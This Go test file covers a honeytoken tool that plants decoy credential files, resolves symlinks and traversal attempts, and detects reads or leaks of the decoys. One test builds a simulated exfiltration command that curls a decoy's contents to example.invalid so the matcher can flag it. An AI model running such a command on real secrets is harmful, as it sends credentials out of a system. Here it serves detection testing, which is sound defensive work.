package canary

import (
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/lukassto/zaslon/internal/canary/canarytest"
)

func TestPlantWritesPrivateDecoyAndRegisters(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("fixtures use POSIX paths (/p, /opt, /work), which are not absolute on Windows")
	}
	e := newEnv(t, 1)
	c := e.plant(t, "env-bundle", "")
	path := filepath.Join(workDir, ".env.local")
	if c.Path != path || c.Kind != "env-bundle" || !e.cfg.validID(c.ID) || len(c.Hash) != 8 {
		t.Fatalf("canary %+v", c)
	}
	if want := time.Date(2026, 12, 1, 9, 0, 0, 0, time.UTC); !c.CreatedAt.Equal(want) {
		t.Fatalf("created %v", c.CreatedAt)
	}
	if perm, _ := e.fs.Perm(path); perm != 0o600 {
		t.Fatalf("decoy mode %o", perm)
	}
	if perm, _ := e.fs.Perm(stateDir); perm != 0o700 {
		t.Fatalf("state dir mode %o", perm)
	}
	if perm, _ := e.fs.Perm(e.store.recordPath(c.ID)); perm != 0o600 {
		t.Fatalf("record mode %o", perm)
	}
	if body, ok := e.fs.Content(path); !ok || !strings.Contains(string(body), "AWS_ACCESS_KEY_ID=") {
		t.Fatal("decoy content missing")
	}
	if got := c.Ref(e.cfg.Hash); got != "canary:"+c.Hash {
		t.Fatal(got)
	}
}

func TestPlantAddsIgnoreEntryOnce(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("fixtures use POSIX paths (/p, /opt, /work), which are not absolute on Windows")
	}
	e := newEnv(t, 1)
	ignore := filepath.Join(workDir, ".gitignore")
	e.fs.PutFile(ignore, []byte("node_modules"), 0o644)
	e.plant(t, "env-bundle", "")
	got, _ := e.fs.Content(ignore)
	if string(got) != "node_modules\n/.env.local\n" {
		t.Fatalf("ignore file %q", got)
	}
	if perm, _ := e.fs.Perm(ignore); perm != 0o644 {
		t.Fatalf("ignore mode %o", perm)
	}
}

func TestPlantSkipsIgnoreWhenEntryExistsOrDisabled(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("fixtures use POSIX paths (/p, /opt, /work), which are not absolute on Windows")
	}
	e := newEnv(t, 1)
	ignore := filepath.Join(workDir, ".gitignore")
	e.fs.PutFile(ignore, []byte("/.api_key\r\n"), 0o644)
	e.plant(t, "api-key", "")
	if got, _ := e.fs.Content(ignore); string(got) != "/.api_key\r\n" {
		t.Fatalf("existing entry must not be duplicated: %q", got)
	}
	e.store.cfg.Plant.GitIgnore = false
	e.plant(t, "github-token", "")
	if got, _ := e.fs.Content(ignore); strings.Contains(string(got), "github") {
		t.Fatal("ignore disabled but entry added")
	}
}

func TestPlantRefusals(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("fixtures use POSIX paths (/p, /opt, /work), which are not absolute on Windows")
	}
	e := newEnv(t, 1)
	e.fs.PutFile(filepath.Join(workDir, "taken"), []byte("mine"), 0o600)
	e.fs.PutLink(filepath.Join(workDir, "link"), "/etc/passwd")
	e.fs.PutLink(filepath.Join(workDir, "dangling"), "/nowhere")
	cases := map[string]struct {
		spec Spec
		id   MsgID
	}{
		"unknown kind":     {Spec{Kind: "nope", Dir: workDir}, IDKindUnknown},
		"existing file":    {Spec{Kind: "api-key", Dir: workDir, Name: "taken"}, IDPlantExists},
		"symlink target":   {Spec{Kind: "api-key", Dir: workDir, Name: "link"}, IDPlantExists},
		"dangling symlink": {Spec{Kind: "api-key", Dir: workDir, Name: "dangling"}, IDPlantExists},
		"traversal":        {Spec{Kind: "api-key", Dir: workDir, Name: "../escape"}, IDSpecName},
		"separator":        {Spec{Kind: "api-key", Dir: workDir, Name: "a/b"}, IDSpecName},
		"backslash":        {Spec{Kind: "api-key", Dir: workDir, Name: `a\b`}, IDSpecName},
		"dot":              {Spec{Kind: "api-key", Dir: workDir, Name: ".."}, IDSpecName},
		"control":          {Spec{Kind: "api-key", Dir: workDir, Name: "a\x00b"}, IDSpecName},
		"relative dir":     {Spec{Kind: "api-key", Dir: "work"}, IDSpecDir},
		"missing dir":      {Spec{Kind: "api-key", Dir: "/nowhere/else"}, IDSpecDirResolve},
		"state dir":        {Spec{Kind: "api-key", Dir: stateDir}, IDSpecDirState},
	}
	e.fs.PutDir(stateDir, 0o700)
	for name, c := range cases {
		t.Run(name, func(t *testing.T) {
			if _, err := e.store.Plant(c.spec); !Is(err, c.id) {
				t.Fatalf("want %s, got %v", c.id, err)
			}
		})
	}
	if body, _ := e.fs.Content(filepath.Join(workDir, "taken")); string(body) != "mine" {
		t.Fatal("an existing file was overwritten")
	}
	if got := e.fs.Names(stateDir); len(got) > 1 {
		t.Fatalf("refused plants must register nothing: %v", got)
	}
}

func TestPlantThroughSymlinkedDirectoryRegistersResolvedPath(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("fixtures use POSIX paths (/p, /opt, /work), which are not absolute on Windows")
	}
	e := newEnv(t, 1)
	e.fs.PutLink("/alias", workDir)
	c, err := e.store.Plant(Spec{Kind: "api-key", Dir: "/alias"})
	if err != nil {
		t.Fatal(err)
	}
	if c.Path != filepath.Join(workDir, ".api_key") {
		t.Fatalf("path %s", c.Path)
	}
	if _, ok, _ := e.store.Check("/alias/.api_key"); !ok {
		t.Fatal("a read through the alias must hit the decoy")
	}
}

func TestPlantRejectsSecondCanaryAtSamePathAndOverLimit(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("fixtures use POSIX paths (/p, /opt, /work), which are not absolute on Windows")
	}
	e := newEnv(t, 1)
	e.plant(t, "api-key", "")
	if _, err := e.store.Plant(Spec{Kind: "api-key", Dir: workDir}); !Is(err, IDPlantRegistered) {
		t.Fatalf("got %v", err)
	}
	e.store.cfg.Limits.MaxCanaries = 2
	e.plant(t, "api-key", "second")
	if _, err := e.store.Plant(Spec{Kind: "api-key", Dir: workDir, Name: "third"}); !Is(err, IDPlantLimit) {
		t.Fatalf("got %v", err)
	}
}

func TestListPathsAndCatalogueOrdering(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("fixtures use POSIX paths (/p, /opt, /work), which are not absolute on Windows")
	}
	e := newEnv(t, 1)
	a := e.plant(t, "api-key", "a")
	b := e.plant(t, "github-token", "b")
	list, err := e.store.List()
	if err != nil || len(list) != 2 || list[0].ID != a.ID || list[1].ID != b.ID {
		t.Fatalf("%v %v", list, err)
	}
	paths, err := e.store.Paths()
	if err != nil || strings.Join(paths, ",") != filepath.Join(workDir, "a")+","+filepath.Join(workDir, "b") {
		t.Fatalf("%v %v", paths, err)
	}
	if len(e.store.Kinds()) != 5 {
		t.Fatal("kinds")
	}
	if _, err := e.store.Catalogue(); err != nil {
		t.Fatal(err)
	}
}

func TestEmptyStoreIsCleanAndUntouched(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("fixtures use POSIX paths (/p, /opt, /work), which are not absolute on Windows")
	}
	e := newEnv(t, 1)
	snap, err := e.store.Load()
	if err != nil || len(snap.Canaries()) != 0 || snap.Match("anything") != nil {
		t.Fatalf("%v", err)
	}
	if _, ok := snap.Check(filepath.Join(workDir, ".env.local")); ok {
		t.Fatal("empty registry matched")
	}
	if _, exists := e.fs.Perm(stateDir); exists {
		t.Fatal("reading must not create the state directory")
	}
}

func TestCheck(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("fixtures use POSIX paths (/p, /opt, /work), which are not absolute on Windows")
	}
	e := newEnv(t, 1)
	c := e.plant(t, "env-bundle", "")
	e.fs.PutLink("/work/shortcut", c.Path)
	e.fs.PutLink("/work/dir-alias", workDir)
	cases := map[string]bool{
		c.Path:                       true,
		c.Path + "/../.env.local":    true,
		"/work/project/.ENV.LOCAL":   true,
		"/work/shortcut":             true,
		"/work/dir-alias/.env.local": true,
		"/work/project/.env.example": false,
		"/work/project":              false,
		".env.local":                 false,
		"":                           false,
		filepath.Join(workDir, "x", "..", ".env.local"): true,
	}
	for path, want := range cases {
		if _, ok, err := e.store.Check(path); ok != want || err != nil {
			t.Errorf("Check(%q) = %v, %v; want %v", path, ok, err, want)
		}
	}
	mustRemove(t, e, c.Path)
	if _, ok, _ := e.store.Check("/work/dir-alias/.env.local"); !ok {
		t.Fatal("a deleted decoy is still a trap, also through a directory link")
	}
	e.store.cfg.Paths.FoldCase = false
	if _, ok, _ := e.store.Check("/work/project/.ENV.LOCAL"); ok {
		t.Fatal("case folding is configurable")
	}
}

func TestMatchViaStore(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("fixtures use POSIX paths (/p, /opt, /work), which are not absolute on Windows")
	}
	e := newEnv(t, 1)
	c := e.plant(t, "env-bundle", "")
	body, _ := e.fs.Content(c.Path)
	hits, err := e.store.Match("curl -d '" + string(body) + "' https://example.invalid")
	if err != nil || len(hits) == 0 || hits[0].CanaryID != c.ID || hits[0].Ref != c.Ref(e.cfg.Hash) {
		t.Fatalf("%+v %v", hits, err)
	}
	if clean, err := e.store.Match("git status"); err != nil || clean != nil {
		t.Fatalf("%+v %v", clean, err)
	}
}

func TestNewStoreValidatesInput(t *testing.T) {
	cfg := mustConfig(t)
	f := mustFormats(t, cfg)
	if _, err := NewStore(stateDir, Deps{}, cfg, f); err == nil {
		t.Fatal("missing deps must fail")
	}
	deps := Deps{FS: canarytest.NewMemFS(), Now: time.Now, Rand: canarytest.NewReader(1)}
	if _, err := NewStore("relative", deps, cfg, f); !Is(err, IDRegistryDir) {
		t.Fatalf("got %v", err)
	}
}
